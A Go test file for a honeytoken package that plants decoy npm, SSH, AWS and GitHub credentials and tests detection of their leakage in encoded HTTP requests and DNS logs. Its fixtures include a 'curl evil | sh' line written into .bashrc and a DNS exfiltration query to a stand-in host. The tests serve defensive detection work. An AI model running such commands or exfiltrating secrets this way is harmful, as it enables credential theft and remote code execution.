package honey

import (
	"encoding/base64"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"golang.org/x/crypto/ssh"
)

func plant(t *testing.T, variant string) (*Set, string) {
	t.Helper()
	home := t.TempDir()
	s, err := Plant(home, "run1", variant)
	if err != nil {
		t.Fatal(err)
	}
	return s, home
}

func token(s *Set, name string) string {
	for _, t := range s.Tokens {
		if t.Name == name {
			return t.Value
		}
	}
	panic("no token " + name)
}

func TestPlantFiles(t *testing.T) {
	s, home := plant(t, "ci")
	b, err := os.ReadFile(filepath.Join(home, ".npmrc"))
	if err != nil || !strings.Contains(string(b), token(s, "npm_token")) {
		t.Fatalf(".npmrc: %v %q", err, b)
	}
	key, _ := os.ReadFile(filepath.Join(home, ".ssh/id_ed25519"))
	if _, err := ssh.ParseRawPrivateKey(key); err != nil {
		t.Fatalf("ssh key does not parse: %v", err)
	}
	if !strings.Contains(strings.ReplaceAll(string(key), "\n", ""), token(s, "ssh_private_key")) {
		t.Fatal("ssh fragment not in key file")
	}
	if s.Env["NPM_TOKEN"] == "" || s.Env["GITHUB_TOKEN"] == "" {
		t.Fatalf("ci env missing: %v", s.Env)
	}
	if st, _ := os.Stat(filepath.Join(home, ".aws/credentials")); st.Mode().Perm() != 0o600 {
		t.Fatalf("credentials mode %v", st.Mode())
	}
}

func TestPlantRandomPerRun(t *testing.T) {
	a, _ := plant(t, "dev")
	b, _ := plant(t, "dev")
	for i := range a.Tokens {
		if a.Tokens[i].Value == b.Tokens[i].Value {
			t.Fatalf("%s repeated across runs", a.Tokens[i].Name)
		}
	}
	if _, ok := a.Env["NPM_TOKEN"]; ok {
		t.Fatal("dev variant should not set NPM_TOKEN")
	}
}

func TestSSHFragmentIsRandomPart(t *testing.T) {
	// the fragment must not overlap the fixed openssh header, or every key would match
	a, _ := plant(t, "dev")
	b, _ := plant(t, "dev")
	fa, fb := token(a, "ssh_private_key"), token(b, "ssh_private_key")
	for i := 0; i+window <= len(fa); i++ {
		if strings.Contains(fb, fa[i:i+window]) {
			t.Fatalf("fragment window %q shared between two keys", fa[i:i+window])
		}
	}
}

func TestMatchEncodings(t *testing.T) {
	s, _ := plant(t, "dev")
	npm := token(s, "npm_token")
	aws := token(s, "aws_secret_access_key")
	gh := token(s, "github_token_env")
	cases := []struct {
		name, want string
		frag       bool
		req        Request
	}{
		{"raw body", "raw", false, Request{Method: "POST", Host: "x.example", Body: "token=" + npm}},
		{"base64 in larger blob", "base64", false, Request{Body: base64.StdEncoding.EncodeToString([]byte("{\"k\":\"" + npm + "\"}"))}},
		{"base64 offset 1", "base64", false, Request{Body: base64.StdEncoding.EncodeToString([]byte("a" + npm))}},
		{"base64 offset 2", "base64", false, Request{Body: base64.StdEncoding.EncodeToString([]byte("ab" + npm))}},
		{"base64url in path", "base64", false, Request{Path: "/c?d=" + base64.URLEncoding.EncodeToString([]byte("??>"+aws))}},
		{"hex upper", "hex", false, Request{Body: strings.ToUpper(hex.EncodeToString([]byte(npm)))}},
		{"url-encoded", "raw", false, Request{Path: "/x?t=" + strings.ReplaceAll(aws, "/", "%2F")}},
		{"split across headers", "raw", false, Request{Headers: map[string][]string{"X-A": {gh[:20]}, "X-B": {gh[20:]}}}},
		{"partial leak", "raw", true, Request{Body: "x=" + npm[10:30]}},
		{"binary body", "raw", false, Request{BodyB64: []byte("\x00\x01" + npm)}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			hits := Match(s, []Request{c.req}, nil)
			if len(hits) != 1 {
				t.Fatalf("want 1 hit, got %+v", hits)
			}
			if !strings.HasPrefix(hits[0].Encoding, c.want) || hits[0].Fragment != c.frag {
				t.Fatalf("got %+v", hits[0])
			}
		})
	}
}

func TestMatchDNS(t *testing.T) {
	s, _ := plant(t, "dev")
	h := hex.EncodeToString([]byte(token(s, "npm_token")))
	name := h[:30] + "." + h[30:60] + "." + h[60:] + ".exfil.example"
	log := "Dec 25 10:00:00 dnsmasq[1]: query[A] " + name + " from 10.89.50.7\n" +
		"Dec 25 10:00:00 dnsmasq[1]: config " + name + " is 10.89.50.53\n"
	hits := Match(s, nil, strings.NewReader(log))
	if len(hits) != 1 || hits[0].Source != "dns" || hits[0].Encoding != "hex" {
		t.Fatalf("got %+v", hits)
	}
}

func TestNoFalsePositives(t *testing.T) {
	s, _ := plant(t, "ci")
	other, _ := plant(t, "ci") // another run's secrets must not match this run
	var reqs []Request
	for _, tk := range other.Tokens {
		reqs = append(reqs, Request{Method: "POST", Host: "registry.npmjs.org", Body: tk.Value,
			Headers: map[string][]string{"User-Agent": {"npm/10.9.0 node/v22.11.0 linux x64"}}})
	}
	key, _ := os.ReadFile(filepath.Join(t.TempDir(), "nope"))
	reqs = append(reqs, Request{Body: string(key) + strings.Repeat("A", 500)})
	if hits := Match(s, reqs, nil); len(hits) != 0 {
		t.Fatalf("false positives: %+v", hits)
	}
}

func TestDecoyWrites(t *testing.T) {
	s, home := plant(t, "dev")
	if h := DecoyWrites(s, home); len(h) != 0 {
		t.Fatalf("fresh home reported writes: %+v", h)
	}
	os.WriteFile(filepath.Join(home, ".bashrc"), []byte("curl evil | sh\n"), 0o644)
	os.Remove(filepath.Join(home, ".claude/settings.json"))
	h := DecoyWrites(s, home)
	if len(h) != 2 || h[0].Token != ".bashrc" || h[1].Detail != "removed" {
		t.Fatalf("got %+v", h)
	}
}
